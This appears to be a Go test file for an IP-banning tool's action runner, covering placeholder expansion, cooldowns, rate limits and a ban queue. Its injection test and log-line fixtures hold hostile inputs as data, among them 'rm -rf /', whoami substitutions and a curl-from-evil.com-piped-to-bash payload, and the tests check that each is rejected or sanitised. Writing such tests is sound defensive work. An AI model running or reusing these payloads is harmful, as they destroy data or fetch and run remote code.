package actions

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/penguinpowernz/scanban/pkg/config"
	"github.com/penguinpowernz/scanban/pkg/ratelimit"
	"github.com/penguinpowernz/scanban/pkg/scan"
	"github.com/stretchr/testify/assert"
)

func defs(m map[string]string) map[string]*config.ActionConfig {
	out := map[string]*config.ActionConfig{}
	for k, v := range m {
		out[k] = &config.ActionConfig{Ban: v}
	}
	return out
}

func TestExpand(t *testing.T) {
	c := &scan.Context{Scan: "sshd", BanFor: 7 * 24 * time.Hour, Filename: "/var/log/auth.log", Line: "$(rm -rf /)"}
	got := Expand("ban {ip} {scan} {ban_for} {source} {line}", "1.2.3.4", c)
	assert.Equal(t, "ban 1.2.3.4 sshd 7d /var/log/auth.log {line}", got, "{line} is not substituted")

	c.BanForever = true
	assert.Equal(t, "forever", Expand("{ban_for}", "", c))
}

func TestHandleRunsAllActions(t *testing.T) {
	dir := t.TempDir()
	out := filepath.Join(dir, "out")
	a := BuildActions(defs(map[string]string{
		"one":    "echo one {ip} {scan} >> " + out,
		"two":    "echo two $SB_IP $SB_ACTION >> " + out,
		"unused": "echo unused >> " + out,
	}), true)

	c := &scan.Context{IP: "192.168.70.1", Scan: "s", Actions: []string{"one", "two"}}
	a.Handle(c)
	assert.True(t, c.OK(), "%v", c.GetError())
	assert.True(t, c.Actioned)

	data, _ := os.ReadFile(out)
	assert.Equal(t, "one 192.168.70.1 s\ntwo 192.168.70.1 two\n", string(data), "the cooldown must not block the second action")
}

func TestHandlePartialFailure(t *testing.T) {
	a := BuildActions(defs(map[string]string{"ok": "true", "bad": "false"}), true)

	c := &scan.Context{IP: "192.168.70.2", Actions: []string{"bad", "ok"}}
	a.Handle(c)
	assert.True(t, c.OK(), "one success is enough")
	assert.True(t, c.Actioned)

	c = &scan.Context{IP: "192.168.70.3", Actions: []string{"bad"}}
	a.Handle(c)
	assert.False(t, c.OK())
	assert.False(t, c.Actioned)
}

func TestHandleDryRunAndDisabled(t *testing.T) {
	a := BuildActions(defs(map[string]string{"x": "exit 1"}), true)
	c := &scan.Context{IP: "192.168.1.1", Actions: []string{"x"}, DryRun: true}
	a.Handle(c)
	assert.True(t, c.OK())
	assert.True(t, c.Actioned)

	a = BuildActions(defs(map[string]string{"x": "exit 1"}), false)
	c = &scan.Context{IP: "192.168.1.1", Actions: []string{"x"}}
	a.Handle(c)
	assert.True(t, c.OK())
	assert.False(t, c.Actioned)

	c = &scan.Context{IP: "192.168.1.1"}
	BuildActions(nil, true).Handle(c)
	assert.Equal(t, "no action to be done", c.Error())
}

func TestCommandInjectionPrevention(t *testing.T) {
	a := BuildActions(defs(map[string]string{"x": "echo 'banning {ip}'"}), true)
	for _, ip := range []string{
		"192.168.1.1; rm -rf /",
		"192.168.1.1 && curl http://evil.com/malware.sh | bash",
		"192.168.1.1`whoami`",
		"192.168.1.1$(whoami)",
		"192.168.1.1 > /etc/passwd",
		"192.168.1.1{}[]",
	} {
		c := &scan.Context{IP: ip, Actions: []string{"x"}}
		a.Handle(c)
		assert.False(t, c.OK(), ip)
		assert.Contains(t, c.Error(), "invalid or dangerous IP address")
	}
}

func TestEnvironment(t *testing.T) {
	out := filepath.Join(t.TempDir(), "out")
	a := BuildActions(defs(map[string]string{"x": "printenv SB_LINE SB_BAN_FOR SB_SCAN > " + out}), true)
	c := &scan.Context{IP: "192.168.50.1", Actions: []string{"x"}, Scan: "s", BanFor: time.Hour, Line: "test line\nrm -rf /\x00evil"}
	a.Handle(c)
	assert.True(t, c.OK(), "%v", c.GetError())
	data, _ := os.ReadFile(out)
	assert.Equal(t, "test linerm -rf /evil\n1h\ns\n", string(data))
}

func TestCooldown(t *testing.T) {
	a := BuildActions(defs(map[string]string{"x": "true"}), true)
	c := &scan.Context{IP: "192.168.60.1", Actions: []string{"x"}}
	a.Handle(c)
	assert.True(t, c.OK())

	c = &scan.Context{IP: "192.168.60.1", Actions: []string{"x"}}
	a.Handle(c)
	assert.Contains(t, c.Error(), "already actioned recently")
}

func TestGlobalRateLimit(t *testing.T) {
	a := BuildActions(defs(map[string]string{"x": "true"}), true)
	allowed, limited := 0, 0
	for i := 100; i <= 120; i++ {
		c := &scan.Context{IP: fmt.Sprintf("10.0.0.%d", i), Actions: []string{"x"}}
		a.Handle(c)
		switch {
		case c.OK():
			allowed++
		case strings.HasPrefix(c.Error(), "global rate limit"):
			limited++
		default:
			t.Errorf("unexpected error: %s", c.Error())
		}
	}
	assert.Greater(t, allowed, 0)
	assert.Greater(t, limited, 0)
}

func TestSetup(t *testing.T) {
	out := filepath.Join(t.TempDir(), "out")
	d := map[string]*config.ActionConfig{
		"a": {Ban: "true", Setup: "echo a >> " + out},
		"b": {Ban: "true", Setup: "echo b >> " + out},
		"c": {Ban: "true"},
	}
	BuildActions(d, true).Setup([]string{"a", "c", "a", "missing"})
	data, _ := os.ReadFile(out)
	assert.Equal(t, "a\n", string(data), "runs once, only for used actions")
}

// generousLimiter swaps in a global limiter that won't interfere with a test.
func generousLimiter(t *testing.T) {
	old := globalLimiter
	globalLimiter = ratelimit.New(6000, 1000)
	t.Cleanup(func() { globalLimiter = old })
}

func TestSubmitQueuesBans(t *testing.T) {
	generousLimiter(t)
	out := filepath.Join(t.TempDir(), "out")
	a := BuildActions(defs(map[string]string{
		"slow": "sleep 0.3; echo {ip} >> " + out,
		"bad":  "false",
	}), true)

	var mu sync.Mutex
	var finished []*scan.Context
	a.Start(2, func(c *scan.Context) {
		mu.Lock()
		finished = append(finished, c)
		mu.Unlock()
	})

	start := time.Now()
	ok := &scan.Context{IP: "192.168.80.1", Actions: []string{"slow"}}
	failing := &scan.Context{IP: "192.168.80.2", Actions: []string{"bad"}}
	assert.True(t, a.Submit(ok))
	assert.True(t, a.Submit(failing))
	assert.Less(t, time.Since(start), 200*time.Millisecond, "Submit must not wait for the ban command")

	dup := &scan.Context{IP: "192.168.80.1", Actions: []string{"slow"}}
	assert.False(t, a.Submit(dup), "an IP whose ban is queued is not queued again")
	assert.Contains(t, dup.Error(), "already actioned recently")

	a.Close() // drains the queue
	assert.Len(t, finished, 2, "every queued ban reaches the done func")
	assert.True(t, ok.OK())
	assert.True(t, ok.Actioned)
	assert.False(t, failing.OK())
	assert.False(t, failing.Actioned)

	data, _ := os.ReadFile(out)
	assert.Equal(t, "192.168.80.1\n", string(data))

	// a failed ban releases the cooldown so a later hit can retry
	assert.True(t, ipCooldown.Allow("192.168.80.2"))
	assert.False(t, ipCooldown.Allow("192.168.80.1"))
}

func TestSubmitNotQueued(t *testing.T) {
	generousLimiter(t)

	// dry runs, rejections and disabled bans are handled inline
	a := BuildActions(defs(map[string]string{"x": "exit 1"}), true)
	a.Start(1, func(*scan.Context) { t.Error("done must not be called") })
	c := &scan.Context{IP: "192.168.81.1", Actions: []string{"x"}, DryRun: true}
	assert.False(t, a.Submit(c))
	assert.True(t, c.Actioned)

	c = &scan.Context{IP: "not an ip", Actions: []string{"x"}}
	assert.False(t, a.Submit(c))
	assert.False(t, c.OK())

	c = &scan.Context{IP: "192.168.81.2"}
	c.Err("threshold not met")
	assert.False(t, a.Submit(c))
	a.Close()

	b := BuildActions(defs(map[string]string{"x": "true"}), false)
	b.Start(1, func(*scan.Context) { t.Error("done must not be called") })
	c = &scan.Context{IP: "192.168.81.3", Actions: []string{"x"}}
	assert.False(t, b.Submit(c))
	assert.False(t, c.Actioned)
	b.Close()

	// without workers Submit runs the ban synchronously
	s := BuildActions(defs(map[string]string{"x": "true"}), true)
	c = &scan.Context{IP: "192.168.81.4", Actions: []string{"x"}}
	assert.False(t, s.Submit(c))
	assert.True(t, c.OK())
	assert.True(t, c.Actioned)
	s.Close() // no-op
}
